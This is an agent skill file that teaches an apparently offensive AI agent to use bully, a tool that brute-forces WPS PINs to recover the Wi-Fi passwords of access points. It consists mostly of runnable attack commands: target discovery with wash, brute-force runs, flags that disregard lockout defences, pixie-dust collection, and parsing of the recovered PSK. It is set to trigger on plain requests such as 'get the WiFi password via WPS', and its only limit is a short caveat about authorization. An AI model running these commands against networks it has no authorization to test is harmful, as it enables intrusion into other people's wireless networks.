---
name: bully
description: Use this skill whenever a task involves attacking WPS (Wi-Fi Protected Setup), brute-forcing a router/access-point WPS PIN, cracking the WPA/WPA2 passphrase of a WPS-enabled AP, recovering a wireless PSK via WPS, or any use of bully (the reaver alternative). Trigger on phrases like "brute force WPS", "crack the WPS pin", "attack the router PIN", "get the WiFi password via WPS", "reaver alternative", "pixie dust setup", "WPS locked AP", or any mention of bully directly — even if the user doesn't name bully explicitly but the task is WPS PIN recovery against a wireless access point.
---

# Bully

## What It Is

Bully is a WPS (Wi-Fi Protected Setup) PIN brute-force tool — a C rewrite and alternative to reaver — that recovers an access point's 8-digit WPS PIN and, from it, the plaintext WPA/WPA2 passphrase. It improves on reaver's handling of timeouts, checksum optimization, and AP lockout states.

**Check installed:** `bully --version` (or `which bully`)
**Requires root** and a wireless interface placed in **monitor mode** (e.g. `wlan0mon` via `airmon-ng start wlan0`). It transmits 802.11 frames, so a capable adapter (packet injection) and root/sudo are mandatory.

---

## How It Works

1. **Association** — bully associates with the target AP on its channel and begins the WPS registrar exchange.
2. **PIN guessing** — it sends WPS M-messages, guessing the first half (4 digits) then the second half (3 digits + checksum), so the keyspace collapses from 10^8 to ~11,000 attempts.
3. **Checksum optimization** — the 8th digit is a computed checksum, so it is never brute-forced.
4. **Response handling** — EAP NACK/timeout responses tell bully whether each half was correct; it advances the index accordingly.
5. **Lockout management** — when the AP rate-limits or locks WPS, bully detects it and can pause/back off rather than wasting attempts.
6. **Key recovery** — once the correct PIN is found, the AP returns the WPA PSK in the WPS exchange, which bully prints.

**Default behavior** (`bully <iface> -b <bssid> -e <essid> -c <channel>`): performs an online sequential WPS PIN brute-force against the named AP, resuming from saved state if a session for that BSSID exists.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `bully <monitor-iface> -b <BSSID> -e <ESSID> -c <channel> [options]`. The monitor interface is the first positional argument.
- **Privileges:** root/sudo required. Interface must already be in monitor mode (`airmon-ng start wlan0`); bully does not create the monitor interface for you.
- **Timeouts:** WPS brute-force is slow — a full sequential run is ~11,000 PINs and can take 4–10+ hours depending on AP response speed and rate-limiting. Budget hours, not minutes; check progress via verbose output rather than waiting blind.
- **Exit codes:** `0` on clean exit / key recovered; non-zero on fatal error (interface not in monitor mode, bad BSSID, no association). Recovery of the PIN/PSK is reported in stdout, not solely via exit code — parse the output for the `PIN` and `KEY`/`PSK` lines.
- **Nothing-found vs failure:** AP lockout (`WPS lockout reported`/`AP rate limiting`) is NOT a tool failure — it means the AP defends against WPS; back off or move on. Failure to associate or "no beacons" means wrong channel/out of range. A completed run with no key means WPS is disabled or hardened.
- **Cleanup:** bully saves session state under `/root/.bully/` (or `~/.bully/`) keyed by BSSID so runs resume. Remove that file for a fresh start. Restore the adapter with `airmon-ng stop wlan0mon` when done.
- **Chain output to:** the recovered PSK feeds directly into connecting/auth tooling; pair with `pixiewps` for an offline pixie-dust attack (orders of magnitude faster on vulnerable chipsets), and `wash`/`airodump-ng` upstream to discover WPS-enabled targets and their BSSID/channel.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Find WPS-enabled APs first | `wash -i wlan0mon` (separate tool) |
| Basic online PIN brute-force | `bully wlan0mon -b <BSSID> -e <ESSID> -c <CH>` |
| AP keeps locking WPS | add `-L` (ignore lockouts) or `-l <secs>` (lockout sleep) |
| Tune attempt pacing | add `-d <ms>` delay and `-T <secs>` timeout |
| Hop to AP channel automatically | add `-S` (sequential channel switch) |
| Resume a previous session | rerun same `-b <BSSID>` (state auto-loaded) |
| Maximum diagnostic detail | add `-v 3` (or `-v 4`) |
| Start from a known PIN half | add `-p <pin>` |
| Offline pixie-dust instead | use `pixiewps` with captured WPS values (separate tool) |

---

## Options Reference

> Confirm exact flags on the installed build with `bully --help` — option support varies slightly between forks.

### Target selection
| Flag | Description |
|------|-------------|
| `<interface>` | Monitor-mode interface (first positional arg, e.g. `wlan0mon`) |
| `-b <bssid>` | Target AP MAC/BSSID |
| `-e <essid>` | Target network name (ESSID) |
| `-c <channel>` | Target channel |

### Attack pacing & robustness
| Flag | Description |
|------|-------------|
| `-d <delay>` | Delay (ms) between PIN attempts |
| `-T <timeout>` | Per-transaction timeout (seconds) before retry |
| `-r <retries>` | Number of EAPOL retransmits before giving up on a packet |
| `-m <time>` | Max time (seconds) to wait for the M5/M7 response |

### Lockout handling
| Flag | Description |
|------|-------------|
| `-l <seconds>` | Sleep time when the AP reports WPS lockout |
| `-L` | Ignore/disregard the AP's WPS lockout state and keep trying |
| `-F` | Fixed/forced — ignore detected NACK/lockout and continue |

### PIN control
| Flag | Description |
|------|-------------|
| `-p <pin>` | Start from / use a specific WPS PIN |
| `-P` | Pixie-dust mode — collect the values needed for an offline attack |

### Behavior & output
| Flag | Description |
|------|-------------|
| `-S` | Sequential channel switching (follow the AP if it hops) |
| `-v <1-4>` | Verbosity level (4 = most detail) |
| `-w` | Write/track WPS state to the session file |
| `--version` | Print version |

---

## Common Commands

```bash
# 0. Put the adapter into monitor mode (prerequisite)
airmon-ng start wlan0                 # creates wlan0mon

# 1. Discover WPS-enabled APs (BSSID + channel) before attacking
wash -i wlan0mon                      # note targets with "Yes" under WPS Locked = No

# 2. Basic WPS PIN brute-force against one AP
bully wlan0mon -b AA:BB:CC:DD:EE:FF -e TargetNet -c 6

# 3. Verbose run with pacing to be gentler / avoid lockout
bully wlan0mon -b AA:BB:CC:DD:EE:FF -e TargetNet -c 6 -d 2000 -T 5 -v 3

# 4. AP keeps locking WPS — sleep on lockout, then resume
bully wlan0mon -b AA:BB:CC:DD:EE:FF -e TargetNet -c 6 -l 60

# 5. Aggressive — disregard lockout reports (noisy, may waste time)
bully wlan0mon -b AA:BB:CC:DD:EE:FF -e TargetNet -c 6 -L

# 6. Pixie-dust collection (then crack offline with pixiewps)
bully wlan0mon -b AA:BB:CC:DD:EE:FF -e TargetNet -c 6 -P

# 7. Tear down monitor mode when finished
airmon-ng stop wlan0mon
```

---

## Caveats

- **Unauthorized Wi-Fi attacks are illegal.** Only attack access points you own or have explicit written authorization to test. Intercepting/recovering wireless keys without permission is a crime in most jurisdictions.
- **Requires monitor mode + injection-capable adapter.** Without monitor mode and a chipset that supports packet injection, bully cannot associate or send WPS frames.
- **Slow by design.** Online WPS brute-force can run many hours; many sessions never complete because the AP locks WPS.
- **Modern APs defend against WPS** — rate-limiting, lockouts, and WPS being disabled by default make many targets immune. Try pixie-dust (`-P` + `pixiewps`) first; it is offline and fast on vulnerable chipsets.
- **Stay on the right channel.** Wrong channel or being out of range yields "no beacons"/association failures — confirm BSSID and channel with `wash`/`airodump-ng`.
- **Proximity to the AP matters.** Weak signal causes timeouts and NACKs that look like failures; get closer or use a better antenna before blaming the tool.
